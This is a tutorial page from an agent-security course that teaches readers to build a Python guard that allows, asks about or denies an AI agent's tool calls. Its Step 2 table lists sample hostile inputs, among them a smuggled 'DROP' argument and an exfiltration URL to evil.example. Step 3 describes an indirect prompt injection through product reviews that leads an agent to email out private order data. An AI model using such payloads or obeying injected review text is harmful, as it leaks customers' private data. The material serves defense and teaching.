# Agent Security: Build

## What you will build

You build a guard: a small policy layer between the model and the tools, in plain Python. The model proposes tool calls, and the guard decides in code whether to allow, ask a person, or deny. It checks arguments and web hosts, and blocks the lethal trifecta. It marks untrusted results and writes an audit log. Tests replay the review attack from Level 2. You need no API key.

!!! tip "Key idea"

    Security decisions belong in code that the model cannot change. The model only proposes; the guard decides.

## Overview

```mermaid
flowchart TD
    S1[1. Describe tools<br/>by effect and data] --> S2[2. Check arguments<br/>and hosts]
    S2 --> S3[3. Block the<br/>lethal trifecta]
    S3 --> S4[4. Ask a person<br/>for high impact]
    S4 --> S5[5. Credentials<br/>and sandbox]
```

*How do the stages build on each other?* Stages 1 to 4 live in `guard.py`. Stage 5 covers what lies outside the guard.

**Your path through this lesson** (45 minutes)

1. How do I describe tools for the guard? (8 min)
2. How do I check arguments and web hosts? (9 min)
3. How do I block the lethal trifecta? (10 min)
4. How do I add approval and an audit log? (9 min)
5. Where do credentials and the sandbox fit? (9 min)

You need [Level 2](../02-trace/index.md), Python 3.11 or later and basic Python. **Lab used in this lesson:** `lab/` in this folder.

Set up once, from a local copy of this repository:

```sh title="Terminal: set up and test the lab"
cd docs/ai-engineering/agent-security/levels/04-build/lab
python3 -m venv .venv
source .venv/bin/activate
python -m pip install -r requirements.txt
python -m pytest -q
```

On 2026-12-12 with Python 3.12 the result was `8 passed`.

## Step 1: How do I describe tools for the guard?

!!! tip "Key idea"

    The guard needs to know what each tool does to the world and what its results contain.

```python title="guard.py (excerpt): tool metadata"
@dataclass(frozen=True)
class Tool:
    name: str
    effect: str                     # "read", "change" or "external"
    private: bool = False           # result contains private data
    untrusted: bool = False         # result contains text from outside
    arg_rules: dict = field(default_factory=dict)  # argument name -> regex
```

| Tool in the tests | effect | private | untrusted |
|---|---|---|---|
| `get_order` | read | yes | no |
| `read_reviews`, `fetch_page` | read | no | yes |
| `change_address` | change | no | no |

*Where is `send_email`?* It has the effect `external`: it can send data out of the shop.

??? question "Quick check: Why does the metadata live in code and not in the tool description that the model reads?"

    The model must not be able to change or ignore it. Descriptions help the model; metadata protects the system.

## Step 2: How do I check arguments and web hosts?

!!! tip "Key idea"

    Deny anything that does not match an allowlist. Unknown tools, odd arguments and unknown hosts are denied.

```python title="guard.py (excerpt): first checks in _decide"
tool = self.tools.get(name)
if tool is None:
    return Decision("deny", f"unknown tool {name}")
for arg, pattern in tool.arg_rules.items():
    if not re.fullmatch(pattern, str(args.get(arg, ""))):
        return Decision("deny", f"invalid argument {arg}")
if "url" in args and urlparse(args["url"]).hostname not in self.allowed_hosts:
    return Decision("deny", "host not on the allowlist")
```

| Proposed call | Decision |
|---|---|
| `get_order(order_id="42; DROP")` | deny: invalid argument |
| `fetch_page(url="https://evil.example/?d=secret")` | deny: host not on the allowlist |
| `send_email(to="x@evil.example")` | deny: recipient must match `@shop.example` |

*Why an allowlist and not a blocklist?* Attackers can always find a host or address that a blocklist does not know.

??? question "Quick check: Why is the host check also a defense against data theft?"

    A web request to an attacker's host can carry secret data in its address. The allowlist blocks that way out.

## Step 3: How do I block the lethal trifecta?

!!! tip "Key idea"

    Track what the session has read. Once it holds private data and untrusted content, deny every external call.

```python title="guard.py (excerpt): track the context and block the trifecta"
if tool.effect == "external" and self.seen_private and self.seen_untrusted:
    return Decision("deny", "lethal trifecta: private data and untrusted content in context")

def record_result(self, name: str, result: str) -> str:
    tool = self.tools[name]
    self.seen_private |= tool.private
    if tool.untrusted:
        self.seen_untrusted = True
        return f"<untrusted_data>\n{result}\n</untrusted_data>"
    return result
```

`test_indirect_injection_is_blocked_by_trifecta` replays the attack. The fake model reads an order, then the reviews, then proposes `send_email`. The guard blocks the email although the person would approve it.

| After call | seen_private | seen_untrusted | `send_email` |
|---|---|---|---|
| `get_order` | yes | no | ask a person |
| `read_reviews` | yes | yes | deny: trifecta |

*Why block even with approval?* A person cannot see that the email body carries stolen data.

??? question "Quick check: The session state never resets. When is that right, and when too strict?"

    It is right within one task, because the context still holds the text. A new task with a fresh context can start with a fresh guard.

## Step 4: How do I add approval and an audit log?

!!! tip "Key idea"

    High-impact actions wait for a person. Every decision is logged, including the reason.

```python title="guard.py (excerpt): the run loop asks a person"
decision = guard.check(name, args)
if decision.action == "ask" and not approve(name, args):
    decision = Decision("deny", "person refused")
if decision.action in ("allow", "ask"):
    guard.record_result(name, tools_impl[name](**args))
```

| Log line in `audit.jsonl` | Use |
|---|---|
| `{"tool": "change_address", "action": "ask", ...}` | who asked for what, and when |
| `{"tool": "send_email", "action": "deny", "reason": "lethal trifecta ..."}` | evidence of an attack attempt |

*What is still missing in the log?* The person's answer. The Level 4 exercise adds it.

!!! warning "Show what will happen"

    An approval prompt must show the real arguments, such as the full recipient and body. "Allow send_email?" alone invites blind clicks.

??? question "Quick check: Why log denied calls, not only the ones that ran?"

    Denied calls show attack attempts and wrong tool use. They are the first signal in Level 5.

## Step 5: Where do credentials and the sandbox fit?

!!! tip "Key idea"

    The guard limits what the model may ask for. Credentials and a sandbox limit what a tool can do, even with a bug.

!!! note "Definition: Sandbox"

    A sandbox is an isolated environment, such as a container without network access, in which code runs with limited rights.

| Layer | Rule for the support agent |
|---|---|
| credentials | the tool server uses its own short-lived token; the model never sees a key |
| scope | the token can read orders and change addresses, nothing else |
| sandbox | code that the agent writes runs in a container without network and secrets |
| downstream checks | the Order Service checks rights itself; it does not trust the agent |

*Why check rights again in the Order Service?* OWASP calls this complete mediation: the downstream system decides, not the model.

See [M2M Authentication](../../../../security/iam/m2m-auth/index.md) for workload identity and short-lived tokens. [Token exchange and downscoping](../../../../security/iam/authorization/oauth2/token-exchange.md) shows which token the agent, the MCP server and the API use.

??? question "Quick check: A tool server holds a token that can also delete orders. No tool deletes. What do you change?"

    Reduce the token's scope to the actions the tools need. A bug or a new tool could otherwise delete.

## Putting it together

```mermaid
sequenceDiagram
    participant M as Fake model
    participant G as Guard
    participant P as Person
    participant T as Tools
    M->>G: change_address(42)
    G->>P: approve with real arguments?
    P-->>G: yes
    G->>T: run with scoped token
    M->>G: send_email after reading reviews
    G-->>M: denied: trifecta, logged
```

*What did you build?* A tested guard that keeps security decisions in code.

**You can now:**

- describe tools by effect and by the data that they return
- deny unknown tools, invalid arguments and unknown hosts
- block external calls once the lethal trifecta is present
- ask a person for high-impact actions and log every decision
- place credentials, scopes and a sandbox around the tools

## Check your understanding

??? question "1. Why must the guard run in code and not as an instruction to the model?"

    An injection can mislead the model, but not code that the model cannot change.

??? question "2. What does the guard track to detect the lethal trifecta?"

    Whether the session has read private data and whether it has read untrusted content.

??? question "3. Spot the mistake: 'We block hosts on a list of known bad domains.'"

    Attackers use new domains. Use an allowlist of known good hosts.

??? question "4. Why is the email blocked even though the person would approve it?"

    The person cannot see that the body contains stolen data. The trifecta rule removes that risk.

??? question "5. What does complete mediation mean for the Order Service?"

    The Order Service checks every request's rights itself instead of trusting that the agent was allowed.

## Next steps

- Practice: [Exercise](exercises.yml) · [Quiz](assessment.yml) · [Interview](interview-questions.yml)
- Next: detect and handle incidents in production in [Level 5](../05-operate/index.md).

## Sources

Checked 2026-12-12. The lab ran with Python 3.12: 8 tests passed.

- [OWASP LLM06:2025 Excessive Agency](https://genai.owasp.org/llmrisk/llm062025-excessive-agency/)
- [OWASP LLM01:2025 Prompt Injection](https://genai.owasp.org/llmrisk/llm01-prompt-injection/)
- [Simon Willison: The lethal trifecta for AI agents (2025-06-16)](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)
